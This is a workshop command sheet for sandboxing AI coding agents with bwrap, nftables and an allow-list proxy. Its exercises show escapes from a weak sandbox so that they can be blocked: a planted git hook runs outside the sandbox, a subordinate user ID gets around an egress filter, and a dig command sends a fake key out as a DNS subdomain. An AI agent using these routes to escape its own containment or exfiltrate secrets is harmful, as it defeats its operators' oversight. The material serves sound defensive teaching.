# Workshop commands

Every command of the workshop slides, in the order of the modules. Copy them from here.
Do not type them from the screen.

- `host$` blocks run on the host, outside the bottle.
- `bottle$` blocks run in the shell that the line before them opens.
- The lab is `~/embottle/lab`. Keep it there: the bottle mounts an empty `/tmp`, so a lab
  under `/tmp` gives wrong results.
- Use a VM if you can. Module 2 runs the probe without a bottle, and module 5 loads
  firewall rules.

## Setup check

```bash
uname -r                          # Linux 6.2 or later
cat /sys/kernel/security/lsm      # "landlock" must be in the list
python3 --version                 # 3.11 or later
bwrap --version
sudo nft --version                # nft is in /usr/sbin, sudo finds it
dig -v; tcpdump --version; curl --version
podman --version                  # optional
embottle --help
```

## Module 2: baseline

```bash
~/embottle/workshop/make-lab.sh
cd ~/embottle/lab
embottle run                      # choose your agent's box command, or the demo sandbox
mv "$(ls -t embottle-*.json | head -1)" before.json
```

## Module 3: filesystem

The first bottle, by hand. It opens a shell in the bottle:

```bash
cd ~/embottle/lab
bwrap --ro-bind / / \
    --dev /dev --proc /proc --tmpfs /tmp \
    --bind "$PWD" "$PWD" \
    --unshare-pid --die-with-parent \
    -- bash
```

The same bottle as the box command:

```bash
embottle run --workspace . -- bwrap --ro-bind / / \
    --dev /dev --proc /proc --tmpfs /tmp \
    --bind "$PWD" "$PWD" \
    --unshare-pid --die-with-parent --
```

Hands-on: plant a git hook from inside the bottle.

```bash
# host$ open the bottle with the bwrap command above, then:
# bottle$
printf '#!/bin/sh\necho escaped > /tmp/escaped\n' > .git/hooks/pre-commit
chmod +x .git/hooks/pre-commit
exit
```

```bash
# host$ the hook runs outside the bottle
git -c user.name=lab -c user.email=lab@example.invalid \
    commit --allow-empty --no-gpg-sign -m test
cat /tmp/escaped                  # prints: escaped
rm .git/hooks/pre-commit /tmp/escaped
```

Block it. `bottle.sh` has the full command (read-only trap paths, hidden secret
directories). Try the same hook again:

```bash
~/embottle/workshop/bottle.sh --step 3 -- bash
# bottle$
printf '#!/bin/sh\necho escaped > /tmp/escaped\n' > .git/hooks/pre-commit
# bash: .git/hooks/pre-commit: Read-only file system
exit
```

```bash
BOTTLE_PRINT=1 ~/embottle/workshop/bottle.sh --step 3 -- bash   # show the bwrap arguments
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 3 --
```

## Module 4: user and sockets

A separate user for the agent:

```bash
sudo useradd --create-home agent
sudo passwd --lock agent
id agent                          # no sudo, docker or wheel group
grep '^agent:' /etc/subuid /etc/subgid   # module 5 needs these lines
sudo -u agent ls ~                # must fail. If not: chmod o-rx ~
```

Sockets: run the probe with an empty `/run` and runtime directory, and no ssh-agent:

```bash
cd ~/embottle/lab
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 4 --
```

## Module 5: egress and DNS

### Filter by user ID, and its gap

The proxy address is `127.0.0.1` here. Every other address is rejected, also your DNS
resolver.

```bash
PROXY=127.0.0.1
sudo nft -f - <<EOF
table inet agent {
  chain out {
    type filter hook output priority 0; policy accept;
    meta skuid "agent" ip daddr != $PROXY reject
    meta skuid "agent" meta nfproto ipv6 reject
  }
}
EOF
# the agent's own uid: 000
sudo -u agent curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
# a subordinate uid: 200
sudo -u agent unshare --user --map-auto --setuid 1 --setgid 1 \
    curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
sudo nft delete table inet agent
```

`000` means blocked, `200` means open. Own `000` and subordinate `200`: the subordinate
user ID goes around the filter.

### Filter by cgroup

Match the slice of the agent user, `user.slice/user-<uid>.slice`, at level 2. Root owns
this slice, so the agent cannot move its processes out of it. Every child stays in it,
also a child under a subordinate user ID.

```bash
uid=$(id -u agent)
sudo loginctl enable-linger agent     # the slice stays, also when no agent process runs
ls -d "/sys/fs/cgroup/user.slice/user-$uid.slice"   # nft needs it before it loads the rule
PROXY=127.0.0.1
sudo nft -f - <<EOF
table inet agent {
  chain out {
    type filter hook output priority 0; policy accept;
    socket cgroupv2 level 2 "user.slice/user-$uid.slice" ip daddr != $PROXY reject
    socket cgroupv2 level 2 "user.slice/user-$uid.slice" meta nfproto ipv6 reject
  }
}
EOF
in_slice() { sudo systemd-run --quiet --uid=agent --slice="user-$uid.slice" --pipe --wait "$@"; }
# the agent's own uid: 000
in_slice curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
# a subordinate uid in the slice: 000 too. This is the fix
in_slice unshare --user --map-auto --setuid 1 --setgid 1 \
    curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
# you, outside the slice: 200
curl -so /dev/null -w '%{http_code}\n' --max-time 5 https://example.org
sudo nft delete table inet agent
```

- `sudo -u agent` does not put a process into this slice: the process stays in your
  session. A login as the agent (ssh, `machinectl shell agent@`) or `systemd-run
  --slice=user-<uid>.slice` does.
- nft changes the path into a cgroup ID when it loads the rule. If the slice goes away
  and comes back, the rule matches nothing. `enable-linger` keeps the slice.
- A slice under your own `user@.service`, for example from `systemd-run --user`, is not
  enough: that subtree is delegated to the user, and a process can move itself out of it.

The same test as your own user, with a control for each check, as one script. It uses
a slice in your `user@.service`, so it shows the bypass and the cgroup match, but not
a slice that the agent cannot leave:

```bash
~/embottle/workshop/flow-test/egress-vm.sh
```

### DNS leak

Two terminals.

```bash
# host$ terminal 1
sudo tcpdump -nli any port 53 | grep leak
```

```bash
# host$ terminal 2: bottle step 4 still has the network
cd ~/embottle/lab
~/embottle/workshop/bottle.sh --step 4 -- bash
# bottle$
dig $(base32 -w0 < fake.key | tr -d =).leak.example
exit
```

Terminal 1 shows the fake key as a subdomain. The fix: a resolver outside the bottle that
refuses names that are not on the list. unbound, in the `server:` section:

```
local-zone: "." refuse
local-zone: "pypi.org." transparent
```

## Module 6: secrets

```bash
cd ~/embottle/lab
bash -c 'source .env && export' | grep WORKSHOP    # the export leak: the fake token
~/embottle/workshop/bottle.sh --step 6 -- env      # the empty environment
~/embottle/workshop/bottle.sh --step 6 -- cat .env # cat: .env: Permission denied
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 6 --
```

The proxy that adds the real token outside the bottle (needs mitmproxy):

```bash
INJECT_TOKEN=<real token> INJECT_HOSTS=api.example.com \
    mitmdump -s ~/embottle/workshop/inject.py
```

## Module 7: outside the bottle

```bash
embottle inventory
```

## Module 8: rerun and compare

```bash
cd ~/embottle/lab
embottle run --workspace . -- ~/embottle/workshop/bottle.sh --step 6 --   # or your bottle
mv "$(ls -t embottle-*.json | head -1)" after.json
embottle compare before.json after.json
```

## Your agent in the bottle

`agent.sh` runs your agent with all blocks of modules 3 to 6. Try it in the lab first, then
in your project:

```bash
cd ~/embottle/lab
~/embottle/workshop/agent.sh -- claude      # or: codex, opencode
```

- The agent gets its own home: `~/.local/state/embottle-agent/home/<agent>`, for its
  state. Your home and your `~/.ssh` are not in the bottle.
- The agent uses your host login. `agent.sh` shares the login file with the bottle
  (`~/.claude/.credentials.json`, `~/.codex/auth.json`,
  `~/.local/share/opencode/auth.json`); it does not copy it. On the first start, the
  agent home gets a copy of `~/.claude.json`: your account, onboarding and user MCP
  servers. Not tested yet: a token refresh inside the bottle. If the agent asks for a
  login later, log in inside the bottle.
- opencode with an API key: `--allow` the host of your model provider and `--env` its
  key, for example `--allow api.anthropic.com --env ANTHROPIC_API_KEY`.
- Your configs are read-only in the bottle: `~/.claude/settings.json`, `CLAUDE.md`,
  agents, skills, hooks, plugins, `~/.codex/config.toml`, `~/.config/opencode`. Edit
  them outside the bottle and keep them in git. `agent.sh` warns about each config that
  is not in a git repository.
- The network is empty. An allow-list proxy outside is the only way out, HTTPS only, and
  it resolves DNS outside. Each agent has its login and model hosts on the list.
- An MCP server or a plugin needs its key and its host: `--env NAME --allow HOST`. An MCP
  server that starts with `npx` also needs `--allow registry.npmjs.org`. Hosts
  that you always need go into `~/.config/embottle-agent/allow`, one per line (in git).
- Gmail, Drive and other connectors are off. For one session only: `--connectors`
  (claude.ai connectors), or `--allow` the host of the service.
- See what the proxy refused: `tail -f ~/.local/state/embottle-agent/egress.log`.
- `BOTTLE_PRINT=1` prints the bwrap arguments.

```bash
# the agent bottle with more for one session
~/embottle/workshop/agent.sh --allow api.githubcopilot.com --env GITHUB_PAT -- claude
```

Test the agent bottle with the probe. Expect exit 0. `WRT-Home`, `WRT-Parent` and
`KID-Home` are `unproven (marker-missing)`: the write worked, but it went into the agent
home, not into yours.

```bash
cd ~/embottle/lab
embottle run --workspace . -- ~/embottle/workshop/agent.sh --
```

Claude Code and Codex start their own sandbox (bwrap) inside this bottle. This is not
tested yet.

### Stronger: the agent user

As the `agent` user of module 4, the bottle also has a different user ID. Not tested on a
host yet.

```bash
sudo -iu agent
# agent$ install your agent and clone your configs from git, then:
git clone https://github.com/tripleight/embottle ~/embottle
cd ~/project                      # the project must belong to the agent user
~/embottle/workshop/agent.sh -- claude
```

If the agent runs in its own slice (module 5), the proxy of `agent.sh` runs in it too,
and the cgroup rule rejects the proxy. Use the rule or `agent.sh`, not both. The empty
network of the bottle does the job of the rule.

## Clean up

```bash
sudo nft delete table inet agent 2>/dev/null
sudo userdel --remove agent
chmod -R u+w ~/embottle/lab && rm -r ~/embottle/lab   # git objects are read-only
rm -r ~/.local/state/embottle-agent   # the agent homes, with their logins
```
